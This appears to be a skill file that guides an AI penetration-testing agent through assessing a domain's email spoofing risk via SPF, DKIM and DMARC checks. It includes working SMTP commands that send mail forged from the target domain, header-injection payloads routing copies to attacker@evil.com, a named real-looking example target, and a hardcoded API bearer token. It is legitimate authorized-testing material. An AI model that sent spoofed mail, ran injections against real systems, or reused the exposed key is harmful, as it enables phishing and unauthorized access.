---
name: email-spoofing
description: "Test for email spoofing vulnerabilities via SPF, DKIM, and DMARC misconfiguration — verify whether attackers can send emails impersonating the target domain for phishing or social engineering attacks."
---

## When to use

- The target organization has email-enabled domains.
- Testing email infrastructure security as part of a VAPT engagement.
- Assessing phishing risk for the target's customers or employees.
- Checking if transactional emails (password reset, OTP, notifications) can be spoofed.
- After discovering MX records during reconnaissance.

## Inputs

| Input | Detail |
|---|---|
| Target domain(s) | Email-enabled domains (e.g., esewa.com.np) |
| MX records | Mail server hostnames |
| Known email patterns | Support email, noreply address, transactional sender |
| Test email account | Your controlled inbox for receiving test emails |
| Recording proxy | DNS lookups only (email sending via direct SMTP) |

## Recording Proxy

DNS and web-based lookups go through the recording proxy:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://dns.google/resolve?name=TARGET_DOMAIN&type=TXT"
```

SMTP tests go DIRECT — email protocols don't traverse HTTP proxy.

## HexBrain Intelligence

Before testing, gather intelligence from HexBrain:

```bash
# 1. Search for email spoofing reports
curl -sS -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  "https://hexbrainai.com/api/v1/reports/search?query=email+spoofing+SPF+DKIM+DMARC+phishing&limit=15"

# 2. Get email security bypass techniques
curl -sS -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  "https://hexbrainai.com/api/v1/bypasses?protection=email_security&limit=15"
```

HexBrain calls go DIRECTLY (no proxy) — they are intelligence lookups, not attack traffic.

## Procedure

### Phase 1 — DNS Record Enumeration

1. **Query SPF record.**

   ```bash
   dig +short TXT TARGET_DOMAIN | grep -i spf
   # Or via DNS-over-HTTPS
   curl -sS "https://dns.google/resolve?name=TARGET_DOMAIN&type=TXT" | \
     python3 -c "import sys,json; [print(r['data']) for r in json.load(sys.stdin).get('Answer',[]) if 'spf' in r.get('data','').lower()]"
   ```

   **SPF analysis checklist:**
   - `~all` (softfail) = emails from unauthorized senders are accepted but marked
   - `-all` (hardfail) = unauthorized emails should be rejected
   - `?all` (neutral) = no policy = **spoofable**
   - `+all` = accept all = **critically spoofable**
   - No SPF record at all = **spoofable**
   - Too many DNS lookups (>10) = SPF broken = **spoofable**

2. **Query DKIM record.**
   ```bash
   # Common DKIM selectors
   for selector in default google s1 s2 k1 k2 selector1 selector2 \
     dkim mail smtp ses mandrill mxvault; do
     RESULT=$(dig +short TXT "${selector}._domainkey.TARGET_DOMAIN")
     [ -n "$RESULT" ] && echo "DKIM_SELECTOR:${selector} -> ${RESULT}"
   done
   ```

3. **Query DMARC record.**
   ```bash
   dig +short TXT _dmarc.TARGET_DOMAIN
   ```

   **DMARC analysis checklist:**
   - `p=none` = monitoring only, no enforcement = **spoofable**
   - `p=quarantine` = spoofed emails go to spam
   - `p=reject` = spoofed emails rejected (strongest)
   - No DMARC record = **spoofable**
   - `sp=none` on subdomain policy = subdomains **spoofable**
   - `pct=` less than 100 = partial enforcement

4. **Query MX records.**
   ```bash
   dig +short MX TARGET_DOMAIN
   ```

### Phase 2 — Configuration Analysis

5. **Assess overall email security posture.**

   | SPF | DKIM | DMARC | Spoofable? |
   |---|---|---|---|
   | Missing | Missing | Missing | **Critical — fully spoofable** |
   | `~all` | Present | `p=none` | **High — softfail + no enforcement** |
   | `-all` | Present | `p=none` | **Medium — hardfail but DMARC monitoring only** |
   | `-all` | Present | `p=quarantine` | **Low — goes to spam** |
   | `-all` | Present | `p=reject` | **Secure — rejected** |
   | `+all` or `?all` | Any | Any | **Critical — SPF allows all** |

6. **Check for SPF includes overflow.** SPF allows max 10 DNS lookups:
   ```bash
   # Count includes/redirects/a/mx/exists mechanisms
   SPF=$(dig +short TXT TARGET_DOMAIN | grep -i spf)
   echo "$SPF" | grep -oE '(include:|redirect=|a:|mx:|exists:)' | wc -l
   # If > 10, SPF is broken (PermError) = treated as no SPF
   ```

7. **Check subdomain email policy.**
   ```bash
   # Subdomains often lack their own SPF/DMARC
   for sub in mail app api dev staging test support; do
     echo "=== ${sub}.TARGET_DOMAIN ==="
     dig +short TXT "${sub}.TARGET_DOMAIN" | grep -i spf
     dig +short TXT "_dmarc.${sub}.TARGET_DOMAIN"
   done
   ```

### Phase 3 — Spoofing Verification

8. **Send test email via SMTP (authorized testing only).** Only perform with explicit authorization:

   ```bash
   # Using swaks (Swiss Army Knife for SMTP)
   swaks --to YOUR_TEST_INBOX@gmail.com \
     --from noreply@TARGET_DOMAIN \
     --server TARGET_MX_SERVER \
     --header "Subject: ARTEX Email Spoofing Test" \
     --body "This is a security test for email spoofing." \
     --timeout 30

   # Or using Python
   python3 -c "
   import smtplib
   from email.mime.text import MIMEText
   msg = MIMEText('ARTEX email spoofing security test')
   msg['Subject'] = 'Security Test - Email Spoofing'
   msg['From'] = 'noreply@TARGET_DOMAIN'
   msg['To'] = 'YOUR_TEST_INBOX@gmail.com'
   try:
       with smtplib.SMTP('TARGET_MX_SERVER', 25, timeout=30) as s:
           s.sendmail('noreply@TARGET_DOMAIN', ['YOUR_TEST_INBOX@gmail.com'], msg.as_string())
           print('EMAIL_SENT: Success')
   except Exception as e:
       print(f'EMAIL_FAILED: {e}')
   "
   ```

9. **Verify email delivery and authentication results.**
   - Check if email arrived in inbox vs spam vs rejected
   - View email headers for SPF/DKIM/DMARC results:
     - `Authentication-Results:` header shows pass/fail
     - `Received-SPF:` shows SPF verdict
     - `DKIM-Signature:` presence/absence

10. **Test subdomain spoofing.** Even if the main domain has strong protections:
    ```bash
    swaks --to YOUR_TEST_INBOX@gmail.com \
      --from admin@support.TARGET_DOMAIN \
      --server TARGET_MX_SERVER \
      --header "Subject: ARTEX Subdomain Spoofing Test"
    ```

### Phase 4 — Advanced Bypass Techniques

11. **Test look-alike domain spoofing (homograph attacks).**
    - Check if similar domains are unregistered:
      - `esewa.com.np` → `esew4.com.np`, `esewa-pay.com.np`, `eṡewa.com.np`
    - This is reconnaissance only — do NOT register domains

12. **Test email header injection.** If the application sends emails with user-controlled input:
    ```bash
    # Test if From/Reply-To can be injected via form fields
    # In password reset, contact forms, or invite features:
    # email=victim@target.com%0aCc:attacker@evil.com
    # email=victim@target.com%0d%0aBcc:attacker@evil.com
    ```

13. **Test SMTP relay (open relay check).**
    ```bash
    # Check if MX server allows relaying from unauthorized senders
    swaks --to YOUR_TEST_INBOX@gmail.com \
      --from test@unrelated-domain.com \
      --server TARGET_MX_SERVER \
      --quit-after RCPT
    # If RCPT TO accepted without auth = open relay
    ```

## Severity Classification

| Finding | Severity | CVSS Estimate |
|---|---|---|
| No SPF + No DMARC (fully spoofable) | High | 7.4 |
| SPF `+all` or `?all` (accepts everything) | High | 7.4 |
| SPF softfail + DMARC `p=none` (spoofable, lands in inbox) | Medium-High | 6.5 |
| DMARC `p=none` only (monitoring, no enforcement) | Medium | 5.5 |
| Subdomain spoofable (main domain protected) | Medium | 5.0 |
| SPF includes overflow (>10 lookups, SPF broken) | Medium | 5.0 |
| Open SMTP relay | High | 7.5 |
| Email header injection in application | Medium-High | 6.5 |
| SPF `-all` + DMARC `p=reject` (properly configured) | Informational | — |

## References

- OWASP Testing Guide — Testing for Email Security
- RFC 7208 — Sender Policy Framework (SPF)
- RFC 6376 — DomainKeys Identified Mail (DKIM)
- RFC 7489 — Domain-based Message Authentication (DMARC)
- CWE-290: Authentication Bypass by Spoofing
- Google Postmaster Tools — Email Authentication

## triage-validation hand-off

After completing email spoofing testing, hand all findings to the [triage-validation](../triage-validation/SKILL.md) skill. Each finding must include:
- Candidate ID: `EMAIL-{sequential}`
- DNS records queried (SPF, DKIM, DMARC) with full values
- Test email sent (if authorized) and delivery result
- Authentication-Results header from received email
- Impact assessment (phishing risk to customers/employees)
- Severity from the classification table above
